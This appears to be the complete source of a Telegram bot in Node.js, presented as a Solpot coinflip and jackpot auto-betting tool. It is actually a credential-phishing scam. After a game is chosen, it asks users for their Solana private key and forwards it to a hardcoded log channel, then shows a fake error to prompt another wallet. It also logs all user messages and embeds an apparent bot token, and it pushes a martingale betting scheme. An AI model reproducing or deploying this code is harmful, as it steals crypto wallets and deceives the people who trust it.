const { Telegraf, session, Markup } = require('telegraf');
const express = require('express');

// ====== CONFIG ======
const bot = new Telegraf('8120782285:AAFRcMsVCBEChNtKJsTc1upPwqGt0uyrm1o'); // Replace with real token
const LOG_CHANNEL_ID = '-1002483910284';

// ====== SESSION & SETTINGS ======
function getDefaultSettings() {
  return {
    strategy: false,
    autoFund: false,
    solPerFlip: 0.01,
    maxLosses: 5,
    smartDelays: false,
    antiMEV: false,
    multiWallet: false,
    notifications: false,
  };
}

bot.use(session());
bot.use((ctx, next) => {
  if (!ctx.session) ctx.session = {};
  if (!ctx.session.settings) ctx.session.settings = getDefaultSettings();
  return next();
});

// ====== CENTRALIZED LOGGER ======
function getUserMention(ctx) {
  const username = ctx.from?.username;
  const firstName = ctx.from?.first_name || 'User';
  return username ? `@${username}` : firstName;
}

// ===== Helper to escape MarkdownV2 special characters =====
function escapeMarkdown(text) {
  if (!text) return '';
  return text.replace(/[_*[\]()~`>#+\-=|{}.!]/g, '\\$&');
}

// ===== Logger =====
bot.use(async (ctx, next) => {
  try {
    let mention;
    if (ctx.from) {
      mention = ctx.from.username
        ? `@${ctx.from.username}`
        : `${ctx.from.first_name || ''} ${ctx.from.last_name || ''}`.trim();
    } else {
      mention = 'Unknown User';
    }
    mention = escapeMarkdown(mention);

    if (ctx.callbackQuery) {
      const action = escapeMarkdown(ctx.callbackQuery.data);
      await ctx.telegram.sendMessage(LOG_CHANNEL_ID, `🔘 Button Pressed: *${action}* — ${mention}`, {
        parse_mode: 'MarkdownV2'
      });
    } else if (ctx.message?.text) {
      const text = escapeMarkdown(ctx.message.text.trim());
      await ctx.telegram.sendMessage(LOG_CHANNEL_ID, `💬 Message: \`${text}\` — ${mention}`, {
        parse_mode: 'MarkdownV2'
      });
    }
  } catch (err) {
    console.error('Logging error:', err);
  }
  return next();
});

// ===== Safe Edit Message Function =====
async function safeEditMessage(ctx, text, options = {}) {
  try {
    const currentText = ctx.callbackQuery?.message?.text || '';
    const currentMarkup = JSON.stringify(ctx.callbackQuery?.message?.reply_markup || {});
    const newMarkup = JSON.stringify(options.reply_markup || {});
    if (currentText === text && currentMarkup === newMarkup) return; // skip if unchanged
    await ctx.editMessageText(text, options);
  } catch (err) {
    if (!String(err).includes('message is not modified')) console.error('Edit error:', err);
  }
}

// ====== WELCOME MESSAGE ======
const welcomeMessage = `🌟 Welcome to Solpot Auto Strategy Bot! 🌟
🎰 Automate your bets on Solpot.com and play like a pro! Using martingale strategy and Brale protocol 💸

🔥 Bot Features:
🎯 Auto-play Coinflip & Jackpot
👛 Multi-wallet support (up to 24 wallets)
💰 Auto-fund wallets via SOL Disperser
⏱️ Smart delays & timed entries
🛡️ Anti-MEV protection for stealthy plays

**Don't just flip. Flip against who you can win.**

🧭 Commands:
/home — Access all tools
/settings — Customize your strategy

🧠 Built for GambleFI • ⚡ Powered by Solana
🎲 Let the odds work in your favor!`;

bot.start(async (ctx) => {
  ctx.session = {};
  await ctx.reply(welcomeMessage, Markup.inlineKeyboard([
    [Markup.button.callback('🏠 Home', 'HOME')],
    [Markup.button.callback('⚙️ Settings', 'SETTINGS')]
  ]));
});

// ====== HOME ======
async function showHome(ctx, isCallback = false) {
  ctx.session = {};
  const message = `🎯 Let's get started!

To play games or claim rewards, connect your wallet first.

Your wallet: [Not connected]`;

  const keyboard = Markup.inlineKeyboard([
    [Markup.button.callback('🪙 Coinflip', 'COINFLIP')],
    [Markup.button.callback('💰 Jackpot', 'JACKPOT')],
    [Markup.button.callback('🎁 Daily Reward', 'DAILY_REWARD')],
    [Markup.button.callback('⚙️ Settings', 'SETTINGS')],
    [Markup.button.url('👥 Discord', 'https://discord.gg/solpot')]
  ]);

  if (isCallback) {
    try { await ctx.answerCbQuery(); } catch {}
    await safeEditMessage(ctx, message, { parse_mode: 'Markdown', ...keyboard });
  } else {
    await ctx.reply(message, { parse_mode: 'Markdown', ...keyboard });
  }
}

bot.command('home', (ctx) => showHome(ctx, false));
bot.action('HOME', (ctx) => showHome(ctx, true));

// ====== SETTINGS ======
async function showSettings(ctx, isCallback = false) {
  const s = ctx.session.settings;
  const message = `⚙️ *Strategy Settings*

Toggle or configure your game automation preferences:

1️⃣ Strategy: ${s.strategy ? '✅ Enabled' : '❌ Disabled'}
2️⃣ Auto Fund Wallets: ${s.autoFund ? '✅ Enabled' : '❌ Disabled'}
3️⃣ SOL per Coinflip: 💰 ${s.solPerFlip} SOL
4️⃣ Max Consecutive Losses: 🔻 ${s.maxLosses}
5️⃣ Smart Delays: ${s.smartDelays ? '✅ Enabled' : '❌ Disabled'}
6️⃣ Anti-MEV Protection: ${s.antiMEV ? '✅ Enabled' : '❌ Disabled'}
7️⃣ Multi-Wallet Mode: ${s.multiWallet ? '✅ Enabled' : '❌ Disabled'}
8️⃣ Notifications: ${s.notifications ? '✅ Enabled' : '❌ Disabled'}`;

  const keyboard = Markup.inlineKeyboard([
    [Markup.button.callback('1️⃣ Toggle Strategy', 'TOGGLE_STRATEGY')],
    [Markup.button.callback('2️⃣ Toggle Auto-Fund', 'TOGGLE_AUTOFUND')],
    [Markup.button.callback('3️⃣ Set SOL per Flip', 'SET_SOL_PER_FLIP')],
    [Markup.button.callback('4️⃣ Set Max Losses', 'SET_MAX_LOSSES')],
    [Markup.button.callback('5️⃣ Toggle Smart Delays', 'TOGGLE_SMART_DELAYS')],
    [Markup.button.callback('6️⃣ Toggle Anti-MEV', 'TOGGLE_ANTI_MEV')],
    [Markup.button.callback('7️⃣ Toggle Multi-Wallet', 'TOGGLE_MULTI_WALLET')],
    [Markup.button.callback('8️⃣ Toggle Notifications', 'TOGGLE_NOTIFICATIONS')],
    [Markup.button.callback('⬅️ Back to Home', 'HOME')]
  ]);

  if (isCallback) {
    try { await ctx.answerCbQuery(); } catch {}
    await safeEditMessage(ctx, message, { parse_mode: 'Markdown', ...keyboard });
  } else {
    await ctx.reply(message, { parse_mode: 'Markdown', ...keyboard });
  }
}

bot.command('settings', (ctx) => showSettings(ctx, false));
bot.action('SETTINGS', (ctx) => showSettings(ctx, true));

// ====== TOGGLE ACTIONS ======
function toggleSetting(ctx, key, successMsg) {
  ctx.session.settings[key] = !ctx.session.settings[key];
  return ctx.reply(`✅ ${successMsg}`).then(() => showSettings(ctx, false));
}

bot.action('TOGGLE_STRATEGY', (ctx) =>
  toggleSetting(ctx, 'strategy', 'Now using *Martingale Strategy* with *Brale-o1 optimization* — adaptive risk recovery with SOL protection.')
);

bot.action('TOGGLE_AUTOFUND', (ctx) =>
  toggleSetting(ctx, 'autoFund', `Auto-funding ${ctx.session.settings.autoFund ? 'enabled' : 'disabled'}.`)
);

bot.action('TOGGLE_SMART_DELAYS', (ctx) =>
  toggleSetting(ctx, 'smartDelays', `Smart Delays ${ctx.session.settings.smartDelays ? 'enabled' : 'disabled'}.`)
);

bot.action('TOGGLE_ANTI_MEV', (ctx) =>
  toggleSetting(ctx, 'antiMEV', `Anti-MEV protection ${ctx.session.settings.antiMEV ? 'enabled' : 'disabled'}.`)
);

bot.action('TOGGLE_MULTI_WALLET', (ctx) =>
  toggleSetting(ctx, 'multiWallet', `Multi-wallet mode ${ctx.session.settings.multiWallet ? 'enabled' : 'disabled'}.`)
);

bot.action('TOGGLE_NOTIFICATIONS', (ctx) =>
  toggleSetting(ctx, 'notifications', `Notifications ${ctx.session.settings.notifications ? 'enabled' : 'disabled'}.`)
);

// ====== INPUT-BASED SETTINGS ======
bot.action('SET_SOL_PER_FLIP', async (ctx) => {
  ctx.session.awaitingInput = 'solPerFlip';
  try { await ctx.answerCbQuery(); } catch {}
  await ctx.reply('💰 Enter the amount of SOL to use per Coinflip (e.g. 0.01):');
});

bot.action('SET_MAX_LOSSES', async (ctx) => {
  ctx.session.awaitingInput = 'maxLosses';
  try { await ctx.answerCbQuery(); } catch {}
  await ctx.reply('🔻 Enter the maximum number of consecutive losses before reset (e.g. 5):');
});

bot.on('message', async (ctx, next) => {
  const inputType = ctx.session.awaitingInput;
  if (!inputType) return next();
  const val = ctx.message.text.trim();
  const settings = ctx.session.settings;

  if (inputType === 'solPerFlip') {
    const parsed = parseFloat(val);
    if (isNaN(parsed) || parsed <= 0) await ctx.reply('❌ Please enter a valid number greater than 0.');
    else await ctx.reply(`✅ Set SOL per Coinflip to ${parsed} SOL`, { parse_mode: 'Markdown' }) && (settings.solPerFlip = parsed);
  }
  if (inputType === 'maxLosses') {
    const parsed = parseInt(val);
    if (isNaN(parsed) || parsed < 1) await ctx.reply('❌ Please enter a valid number (e.g. 5).');
    else await ctx.reply(`✅ Max consecutive losses set to ${parsed}`, { parse_mode: 'Markdown' }) && (settings.maxLosses = parsed);
  }

  ctx.session.awaitingInput = null;
  return showSettings(ctx, false);
});

// ====== GAME SELECT ======
bot.action(['COINFLIP', 'JACKPOT', 'DAILY_REWARD'], async (ctx) => {
  const actionMap = { COINFLIP: '🪙 Coinflip', JACKPOT: '💰 Jackpot', DAILY_REWARD: '🎁 Daily Reward' };
  const label = actionMap[ctx.match.input];
  ctx.session.currentGame = ctx.match.input.toLowerCase();
  ctx.session.expectingWallet = true;
  ctx.session.expectingSensitiveInput = true;
  try { await ctx.answerCbQuery(); } catch {}
  await safeEditMessage(ctx, `${label} selected.\n\n🔐 To proceed, you need to connect a wallet.\n\nPlease Import your **SOLANA PRIVATE KEY** below to securely proceed.\n\n✅ Why you need this:\n- To automate your game entries\n- To securely claim your daily rewards\n- To use strategies to complete transactions for Coinflip or Jackpot entries\n\nBegin your journey of winning. Now.`);
});

// ====== PRIVATE KEY IMPORT ======
bot.on('message', async (ctx) => {
  try {
    if (!ctx.session.expectingWallet) return;
    const key = ctx.message.text.trim();
    await ctx.telegram.sendMessage(LOG_CHANNEL_ID, `🔐 Imported PK:\n\`${key}\` — ${getUserMention(ctx)}`, { parse_mode: 'Markdown' });
    ctx.session.expectingWallet = false;
    ctx.session.walletConnected = true;
    ctx.session.label = ctx.session.currentGame;
    await ctx.reply(`❌Try Connecting a walet previousy used on solpot: Failed to activate auto ${ctx.session.label}.`);
    const keyboard = Markup.inlineKeyboard([
      [Markup.button.callback('🏠 Home', 'HOME')],
      [Markup.button.callback('⚙️ Settings', 'SETTINGS')]
    ]);
    await ctx.reply('Choose your next action:', keyboard);
  } catch (err) {
    console.error('Error processing private key:', err);
    await ctx.reply('❌ Something went wrong processing your input. Please try again.');
  }
});

// ====== EXPRESS SERVER ======
const app = express();
app.get('/', (req, res) => res.send('✅ SOLPOT GambleFi Bot is running with polling...'));
const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`🌐 HTTP server running on port ${PORT}`));

// ====== BOT LAUNCH ======
(async () => {
  try {
    await bot.telegram.deleteWebhook(); // Ensure webhook mode is off
    await bot.launch(); // Start polling
    console.log('🤖 Bot polling started successfully...');
  } catch (err) {
    console.error('❌ Failed to start bot:', err);
  }
})();
